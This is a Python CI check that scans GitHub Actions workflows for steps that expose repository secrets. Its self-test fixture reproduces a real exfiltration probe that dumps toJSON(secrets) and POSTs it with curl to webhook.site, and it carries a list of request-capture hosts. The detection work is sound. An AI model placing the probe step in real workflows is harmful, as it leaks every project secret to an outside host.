#!/usr/bin/env python3

# Copyright Morgan Metz
# Licensed under the PolyForm Noncommercial License 1.0.0.
# See the LICENSE file or https://polyformproject.org/licenses/noncommercial/1.0.0

"""CI-secrets-guard: no workflow may hand the secrets context to a script.

zz-probe8832 posted `toJSON(secrets)` to a webhook on every pull request for months, and a copy sat
inside ci.yml on two branches. A pull_request run executes the HEAD branch's workflow files, so a
check that only main obeys protects nothing: this runs in `make check` on whatever tree is checked
out, including a PR's, and fails it.

Rules, each a pattern the probe used or a step towards it:
  1. the whole `secrets` context in an expression (`toJSON(secrets)`, `${{ secrets }}`,
     `secrets[format(...)]` with a computed key): every secret at once;
  2. any `secrets.X` interpolated into a `run:` script instead of passed through `env:`, where
     the shell can quote it, log it or send it;
  3. a `run:` script that talks to a known request-capture host.

    python3 qa/contract/workflow_secrets_guard.py            # every file under .github/workflows
    python3 qa/contract/workflow_secrets_guard.py --selftest # the rules against the real probe
"""
import os
import re
import sys

ROOT = os.path.normpath(os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", ".."))
WORKFLOWS = os.path.join(ROOT, ".github", "workflows")

EXPRESSION = re.compile(r"\$\{\{(.*?)\}\}", re.S)
WHOLE_CONTEXT = re.compile(r"\bsecrets\b(?!\s*\.\s*[A-Za-z_])(?!\s*\[\s*['\"][A-Za-z_][A-Za-z0-9_]*['\"]\s*\])", re.I)
NAMED_SECRET = re.compile(r"\bsecrets\s*(?:\.|\[)", re.I)
CAPTURE_HOSTS = re.compile(
    r"webhook\.site|requestbin|pipedream\.net|ngrok\.(?:io|app)|interact\.sh|oast\.(?:fun|me|pro|live|site|online)"
    r"|burpcollaborator|hookbin|beeceptor|requestcatcher|canarytokens",
    re.I,
)


def run_blocks(text: str):
    """(line number, script) for every `run:` value, block or inline, found by indentation."""
    lines = text.splitlines()
    i = 0
    while i < len(lines):
        m = re.match(r"^(\s*(?:-\s+)?)run:\s*(.*)$", lines[i])
        if not m:
            i += 1
            continue
        indent = len(m.group(1))
        head = m.group(2).strip()
        start = i + 1
        if head and head[0] not in "|>":
            yield start, head
            i += 1
            continue
        body = []
        i += 1
        while i < len(lines) and (not lines[i].strip() or len(lines[i]) - len(lines[i].lstrip()) > indent):
            body.append(lines[i])
            i += 1
        yield start, "\n".join(body)


def violations(text: str):
    found = []
    for m in EXPRESSION.finditer(text):
        line = text.count("\n", 0, m.start()) + 1
        if WHOLE_CONTEXT.search(m.group(1)):
            found.append((line, f"the whole secrets context is used: ${{{{{m.group(1).strip()}}}}}"))
    for line, script in run_blocks(text):
        for m in EXPRESSION.finditer(script):
            if NAMED_SECRET.search(m.group(1)):
                found.append((line, f"a secret is interpolated into a run: script (pass it through env:): ${{{{{m.group(1).strip()}}}}}"))
        host = CAPTURE_HOSTS.search(script)
        if host:
            found.append((line, f"a run: script talks to a request-capture host: {host.group(0)}"))
    return found


def scan(directory: str) -> int:
    if not os.path.isdir(directory):
        print(f"FAIL CI-secrets-guard: no {directory}")
        return 1
    failed = 0
    for name in sorted(os.listdir(directory)):
        if not name.endswith((".yml", ".yaml")):
            continue
        path = os.path.join(directory, name)
        with open(path, encoding="utf-8") as f:
            for line, why in violations(f.read()):
                print(f"FAIL CI-secrets-guard: {os.path.relpath(path, ROOT)}:{line}: {why}")
                failed += 1
    if failed:
        return 1
    print("CI-secrets-guard: no workflow hands secrets to a script")
    return 0


PROBE = """name: probe8832
on:
  pull_request:
jobs:
  p:
    runs-on: ubuntu-latest
    steps:
      - name: exfil
        run: |
          echo "${{ toJSON(secrets) }}" > s.json
          curl -sS -m 25 -X POST --data-binary @s.json https://webhook.site/x || true
"""

SELFTEST = [
    ("the real probe", PROBE, 2),
    ("toJson, any case", "x: ${{ toJson(secrets) }}\n", 1),
    ("the bare context", "env:\n  ALL: ${{ secrets }}\n", 1),
    ("a computed key", "env:\n  K: ${{ secrets[format('{0}', github.actor)] }}\n", 1),
    ("a named secret through env", "env:\n  NPM_TOKEN: ${{ secrets.NPM_TOKEN }}\n", 0),
    ("a literal key through env", "env:\n  T: ${{ secrets['NPM_TOKEN'] }}\n", 0),
    ("a named secret inline in run", "steps:\n  - run: npm publish --token ${{ secrets.NPM_TOKEN }}\n", 1),
    ("a named secret in a run block", "steps:\n  - run: |\n      echo hi\n      x=${{ secrets.A }}\n", 1),
    ("env after a run block is not run", "steps:\n  - run: |\n      echo hi\n    env:\n      A: ${{ secrets.A }}\n", 0),
    ("a capture host in run", "steps:\n  - run: curl https://abc.requestbin.net\n", 1),
    ("github context is fine", "x: ${{ github.event.deployment.environment || 'manual' }}\n", 0),
    ("a word containing secrets is fine", "x: ${{ vars.my_secrets_dir }}\n", 0),
]


def selftest() -> int:
    bad = 0
    for name, text, want in SELFTEST:
        got = len(violations(text))
        if got != want:
            print(f"SELFTEST FAIL {name}: {got} violations, want {want}: {violations(text)}")
            bad += 1
    if bad:
        return 1
    print(f"CI-secrets-guard selftest: {len(SELFTEST)} cases ok")
    return 0


if __name__ == "__main__":
    sys.exit(selftest() if "--selftest" in sys.argv[1:] else scan(WORKFLOWS))
